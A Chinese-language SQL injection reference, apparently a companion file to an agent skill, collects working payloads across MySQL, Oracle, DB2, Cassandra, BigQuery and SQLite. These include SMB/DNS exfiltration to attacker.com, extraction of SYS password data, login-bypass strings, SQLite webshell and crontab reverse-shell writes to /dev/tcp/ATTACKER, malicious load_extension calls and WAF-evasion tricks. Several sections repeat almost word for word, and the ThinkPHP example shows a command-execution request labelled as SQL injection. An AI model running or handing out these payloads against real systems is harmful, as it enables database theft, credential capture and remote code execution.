# SQL 注入 — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含额外攻击场景、CVE 案例研究以及来自真实项目的注入技术。
## 1. SMB 带外数据外带（Windows 上的 MySQL）

当 MySQL 服务器运行在 Windows 上且允许出站 SMB 时：

```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT user()), '.attacker.com\\share'));
-- 触发 SMB 连接 → 通过主机名携带数据发起 DNS 查询

-- 更完整的写法：
SELECT LOAD_FILE(CONCAT('\\\\attacker-ip\\', user(), '\\l.txt'));
-- 发起 SMB 认证 → 攻击者用 Responder 捕获 NTLMv2 哈希
```

**与 DNS 外带对比**：SMB 外带还能泄漏 NTLM 哈希，从而可离线破解密码。DNS 外带在穿越防火墙方面更可靠。
## 2. KEY 注入 / URI 注入

除 GET/POST 参数之外，SQL 注入也可能出现在较少被测试的位置：

| 注入点 | 示例 |
|---|---|
| JSON 键名 | `{"admin' OR 1=1--": "value"}` — 若键被用于列名 |
| URI 路径段 | `/api/users/1 OR 1=1` — 若路径参数进入 SQL |
| HTTP 头 | `X-Forwarded-For: 127.0.0.1' OR 1=1--` |
| Cookie 值 | `session=abc' UNION SELECT...` |
| Multipart 文件名 | `filename="test' OR '1'='1.jpg"` |
| API 排序参数进入 ORDER BY | `?sort=name;SELECT SLEEP(5)--` |
## 3. INSERT / DELETE / UPDATE 注入的差异

多数 SQLi 教程只讲 SELECT。真实应用会使用 INSERT/UPDATE/DELETE，其利用策略各不相同：

### INSERT 语句注入

```sql
-- 原始语句：INSERT INTO logs (user, action) VALUES ('INPUT', 'login');
-- 在 user 字段注入：
INPUT: admin', 'login'), ('attacker', (SELECT password FROM users LIMIT 1))--
-- 结果：INSERT INTO logs (user, action) VALUES ('admin', 'login'), ('attacker', 'actual_password')--', 'login');
-- 将数据外带到可见的日志表中
```

### UPDATE 语句注入

```sql
-- 原始语句：UPDATE users SET email='INPUT' WHERE id=5;
-- 注入：'), admin=1 WHERE username='victim'--
-- 结果：UPDATE users SET email=''), admin=1 WHERE username='victim'--' WHERE id=5;
-- 提升受害者的权限
```

### DELETE 语句注入

```sql
-- 应用自身的语句（可注入的汇聚点）：DELETE FROM cart WHERE item_id='INPUT' AND user_id=5;
-- 非破坏性验证：用基于时间的载荷确认注入，而不是扩大 WHERE 条件：
-- 注入：1' AND IF((SELECT 1),SLEEP(5),0)-- 
-- 注意：布尔型载荷（例如 1' OR '1'='1）会匹配所有行（DoS / 数据破坏）— 不要对真实数据执行。
```## 4. CVE 案例：ThinkPHP5 SQL 注入

ThinkPHP5 框架的 `where` 方法对数组参数处理不当：

```
POST /index/think\app/invokefunction
Content-Type: application/x-www-form-urlencoded

function=call_user_func_array&vars[0]=system&vars[1][]=id
```

使用 `updatexml` 的报错注入提取：

```sql
id=1' AND updatexml(1, concat(0x7e, (SELECT user()), 0x7e), 1)--
```## 5. CVE 案例：Django GIS SQL 注入（CVE-2020-9402）

在 Oracle 后端上，Django 的 GIS `GeoQuerySet` 方法（例如使用 `RawSQL` 的 `annotate`）允许通过 `utl_inaddr.get_host_name` 进行报错注入：

```sql
-- Oracle 报错注入外带：
' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))--
-- Oracle 抛出 ORA-29257，错误信息中包含用户名

-- Oracle 上基于 DNS 的带外外带：
' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com')--
```

**要点**：Oracle 特有函数（`utl_inaddr`、`utl_http`、`dbms_ldap`）是强大的带外通道，可绕过大多数防火墙限制。
## 6. 通过不同 SQL 动词的注入

应用可能对同一端点使用不同的 HTTP 方法与 SQL 动词：

```text
GET  /api/items?id=1      → SELECT（读取）
POST /api/items            → INSERT（创建）
PUT  /api/items/1          → UPDATE（修改）
DELETE /api/items/1        → DELETE（删除）

每个动词都会构造不同的 SQL 语句。
要测试所有动词，而不只是 UI 中展示的那一个。
```## 7. 通用密码绕过模式

```sql
-- 标准写法：
admin'--
admin' OR 1=1--
' OR '1'='1

-- 带括号（PHP 应用中常见）：
') OR ('1'='1
') OR 1=1--

-- 注释变体：
admin'/*
admin' OR 1=1#

-- 无引号（数字上下文）：
1 OR 1=1
0 OR 1=1
```## 8. DB2 注入要点

DB2 使用独特的语法与系统表。

### 枚举
```sql
SELECT versionnumber, version_timestamp FROM sysibm.sysversions
SELECT schemaname FROM syscat.schemata
SELECT inst_name FROM sysibmadm.env_inst_info
SELECT 1 FROM sysibm.sysdummy1   -- 等价于 Oracle 的 DUAL
```

### 盲注
```sql
-- 逐字符提取：
AND ascii(substr((SELECT user FROM sysibm.sysdummy1),1,1)) > 64

-- 行选取（无 LIMIT）：
SELECT column FROM table FETCH FIRST 1 ROWS ONLY

-- 通过笛卡尔积实现时间盲注（无 SLEEP）：
AND 1=(SELECT COUNT(*) FROM sysibm.sysdummy1 a, sysibm.sysdummy1 b, sysibm.sysdummy1 c)
```

### 命令执行
```sql
-- 仅限 IBM i（AS/400）：
CALL QSYS2.QCMDEXC('COMMAND_HERE')
```

### WAF 绕过
```sql
-- 通过 chr() 拼接避开引号：
chr(65)||chr(68)||chr(77)||chr(73)||chr(78)   -- 'ADMIN'
```## 9. Cassandra 注入要点（CQL）

Cassandra 查询语言在注入方面限制很大：

### 关键限制
- 无 JOIN、无 UNION、无子查询
- WHERE 子句中无 `OR` 运算符
- 无 `SLEEP()` 或延时函数
- 无内置 `USER()` 函数

### 认证绕过
```sql
-- 空字节截断：
admin' ALLOW FILTERING; %00

-- 多行注释闭合：
admin'/*    （在用户名中）
*/and pass>'  （在密码中）
```

### 注释
```sql
/* 多行注释 */
-- 没有单行注释语法
```## 10. BigQuery 注入要点

Google BigQuery 使用反引号包裹标识符，且缺少传统的盲注技术。

### 识别
```sql
-- 反引号语法很有辨识度：
SELECT * FROM `project.dataset.table`

-- 系统变量：
SELECT @@project_id
```

### 枚举
```sql
SELECT schema_name FROM INFORMATION_SCHEMA.SCHEMATA
-- 要求使用完全限定表名：project.dataset.table
```

### 报错注入
```sql
-- 除零：
' OR if(1/(length((select('a')))-1)=1,true,false) OR '
```

### 布尔盲注
```sql
' AND SUBSTRING((SELECT schema_name FROM INFORMATION_SCHEMA.SCHEMATA LIMIT 1),1,1)='A' --
```

### 关键说明
- 没有原生 `SLEEP()` 函数用于时间盲注
- 注释：`#`、`/* */`
- 不支持堆叠查询
## 11. SQLite 注入到 RCE

SQLite 支持文件操作，可升级为代码执行。

### 枚举
```sql
SELECT name FROM sqlite_master WHERE type='table'
SELECT sql FROM sqlite_master WHERE name='target_table'
SELECT * FROM pragma_table_info('target_table')
```

### 通过 ATTACH DATABASE 写 webshell
```sql
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.cmd (payload text);
INSERT INTO pwn.cmd VALUES ('<?php system($_GET["c"]); ?>');
```

### 写 cron 任务
```sql
ATTACH DATABASE '/var/spool/cron/crontabs/www-data' AS cron;
CREATE TABLE cron.job (payload text);
INSERT INTO cron.job VALUES ('* * * * * /bin/bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"');
```

### load_extension（若启用）
```sql
-- 加载共享库实现 RCE（很少启用）：
SELECT load_extension('/tmp/evil.so')
-- Windows UNC 路径变体：
SELECT load_extension('\\attacker\share\evil.dll')
```

### writefile（若可用）
```sql
SELECT writefile('/var/www/html/shell.php', '<?php system($_GET["c"]); ?>');
```

### 报错注入
```sql
-- 通过不存在的函数触发错误：
CASE WHEN [condition] THEN 1 ELSE load_extension(1) END
```

### 时间盲注（无 SLEEP）
```sql
-- 用 CPU 密集运算作延时：
AND 1=LIKE('ABCDEFG', UPPER(HEX(RANDOMBLOB(500000000/2))))
```## 12. WAF 绕过矩阵

### 不允许空格
```sql
/**/UNION/**/SELECT/**/1,2,3
UNION%09SELECT%091,2,3     -- 制表符
UNION%0BSELECT%0B1,2,3    -- 垂直制表符
UNION(SELECT(1),(2),(3))   -- 用括号代替空格
```

### 不允许逗号
```sql
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
-- 用 CASE/JOIN 替换
SELECT CASE WHEN 1=1 THEN 1 END FROM dual
-- 在 LIMIT 中用 OFFSET 代替逗号：
LIMIT 1 OFFSET 0
```

### 多语种（Polyglot）注入
```sql
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

### 路由式注入
```sql
-- 嵌套查询，内层结果成为外层的一部分：
1' UNION SELECT 0x2720554e494f4e2053454c454354 -- （十六进制编码的第二阶段）
```

### 二次注入
```
第 1 步：注册用户名：admin'--
第 2 步：以 admin'-- 登录（存入会话）
第 3 步：修改密码 → UPDATE users SET password='new' WHERE user='admin'--'
        实际修改了 admin 的密码
```## 13. 面向 CTF 的技术

### handler（绕过 SELECT 过滤）
```sql
-- 当 SELECT 被拦截时：
handler `table_name` open as a;
handler `a` read next;
handler `a` close;
```

### prepare + hex（绕过关键字过滤）
```sql
SET @a=0x73656c65637420757365722829;  -- "select user()" 的十六进制
PREPARE execsql FROM @a;
EXECUTE execsql;
```

### innodb_table_stats（绕过 information_schema 过滤）
```sql
-- 当 'information_schema' 或 'or' 被过滤时：
SELECT table_name FROM mysql.innodb_table_stats WHERE database_name=database()
```

### 无列名注入
```sql
-- 当列名未知时：
SELECT `3` FROM (SELECT 1,2,3 UNION SELECT * FROM target_table)a LIMIT 1,1
-- 反引号中的数字表示按位置的列
```

### 双写绕过
```sql
-- 当关键字被删除一次时：
uunionnion sselectelect 1,2,3 ffromrom target
-- 删除后变为：union select 1,2,3 from target
```

### group_concat 替代方案
```sql
-- 当 group_concat 被过滤时，用 GROUP BY 触发报错：
SELECT COUNT(*), CONCAT((SELECT database()), FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x
```## 14. DB2 注入要点

DB2 使用不同的系统目录，并具备独特能力：

```sql
-- 版本探测
SELECT versionnumber, version_timestamp FROM sysibm.sysversions

-- 当前用户
SELECT user FROM sysibm.sysdummy1

-- 模式枚举
SELECT schemaname FROM syscat.schemata
SELECT name, tbname FROM sysibm.syscolumns WHERE tbname='USERS'

-- 盲注
SELECT CASE WHEN (1=1) THEN 'a' ELSE 'b' END FROM sysibm.sysdummy1
-- 逐字符提取：
SELECT ascii(substr(user,1,1)) FROM sysibm.sysdummy1

-- 时间盲注（笛卡尔积放大）
SELECT count(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3

-- 命令执行（IBM i / AS/400）
CALL QSYS2.QCMDEXC('COMMAND_STRING')

-- WAF 绕过：不使用引号的拼接
chr(65)||chr(68)||chr(77)||chr(73)||chr(78)
```## 15. Cassandra（CQL）注入要点

与 SQL 相比，Cassandra 查询语言的限制很大：

```
-- 与 SQL 的关键差异：
-- * 无 JOIN、无 UNION、无子查询
-- * WHERE 子句中无 OR 运算符
-- * 无 SLEEP() 或延时函数
-- * 无内置 USER() 函数
-- * 注释仅支持 /* ... */

-- 登录绕过：
username: admin' ALLOW FILTERING; %00
-- 多行注释绕过：
username: admin'/*
password: */and pass>'

-- CQL 中通过 IF() 进行布尔提取：
SELECT * FROM users WHERE user='admin' IF EXISTS
```## 16. BigQuery 注入要点

Google BigQuery 使用反引号，语法独特：

```sql
-- 识别：标识符使用反引号语法
SELECT * FROM `project.dataset.table`

-- 系统信息
SELECT @@project_id

-- 模式枚举
SELECT * FROM `project.dataset.INFORMATION_SCHEMA.SCHEMATA`
-- 完全限定：project.dataset.INFORMATION_SCHEMA.TABLES

-- 注释：# 与 /* */

-- 报错注入（除零）：
' OR if(1/(length((select('a')))-1)=1,true,false) OR '

-- 布尔型
' AND SUBSTRING((SELECT column FROM dataset.table LIMIT 1),1,1)='A

-- 重要：没有原生 SLEEP() 函数
-- 使用标准函数无法实现时间盲注

-- UNION 模板：
' UNION ALL SELECT (SELECT @@project_id),2,3--
```## 17. SQLite 注入到 RCE

SQLite 具备强大的文件系统交互能力：

```sql
-- 枚举
SELECT name FROM sqlite_master WHERE type='table'
SELECT sql FROM sqlite_master WHERE name='users'
SELECT * FROM pragma_table_info('users')

-- 盲注
SELECT CASE WHEN (1=1) THEN 'a' ELSE 'b' END
-- 基于十六进制的逐字符提取：
SELECT hex(substr(password,1,1)) FROM users LIMIT 1

-- 报错注入
SELECT CASE WHEN [BOOLEAN] THEN 1 ELSE load_extension(1) END

-- 时间盲注（重计算）
SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))

-- 通过 ATTACH DATABASE 实现 RCE（写 webshell）
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.exp (payload TEXT);
INSERT INTO pwn.exp VALUES ('<?php system($_GET["c"]); ?>');

-- 通过 ATTACH DATABASE 实现 RCE（写 crontab）
ATTACH DATABASE '/var/spool/cron/crontabs/www-data' AS pwn;
CREATE TABLE pwn.exp (payload TEXT);
INSERT INTO pwn.exp VALUES ('* * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1');

-- 通过 load_extension 实现 RCE
-- 先编译带 init 函数的共享库，然后：
SELECT load_extension('/tmp/evil.so','init_func');
-- Windows UNC：SELECT load_extension('\\attacker\share\evil.dll');

-- 写文件（若启用）
SELECT writefile('/var/www/html/shell.php', '<?php system($_GET["c"]); ?>');
```## 18. CTF SQL 注入技术

### handler 绕过（当 SELECT 被过滤）
```sql
-- MySQL 特有的 SELECT 替代方式：
handler `tablename` open as a;
handler `a` read next;
handler `a` close;
```

### prepare + hex（当关键字被过滤）
```sql
SET @a=0x73656C65637420757365722C70617373776F72642066726F6D207573657273;
-- 即：select user,password from users 的十六进制
prepare execsql from @a;
execute execsql;
```

### innodb_table_stats（绕过 information_schema 过滤）
```sql
-- 当 'information_schema' 或 'or' 被过滤时：
SELECT table_name FROM mysql.innodb_table_stats WHERE database_name=database()
```

### 无列名注入
```sql
-- 当列名未知时：
SELECT `1` FROM (SELECT 1,2,3 UNION SELECT * FROM users)a
-- 反引号中的数字对应列位置
```

### 双写绕过
```sql
-- 当关键字被删除一次时：
uunionnion sselectelect ffromrom
-- 过滤删除后变为：union select from
```

### XOR 盲注
```sql
-- 当多数运算符被过滤但 ^ 仍可用时：
id=1^(ascii(substr((select(flag)from(flag)),1,1))>100)^1
```

### PIPES_AS_CONCAT 模式
```sql
-- 当 || 未被过滤时：
SET sql_mode=PIPES_AS_CONCAT;
SELECT 1||flag FROM flag
-- || 此时作为字符串拼接而非 OR
```

### 重命名/改表技巧
```sql
-- 将 flag 表重命名为符合应用预期查询的名字：
ALTER TABLE flag RENAME TO words;
ALTER TABLE words ADD COLUMN id INT DEFAULT 1;
-- 应用查询：SELECT * FROM words WHERE id=1 → 返回 flag 数据
```
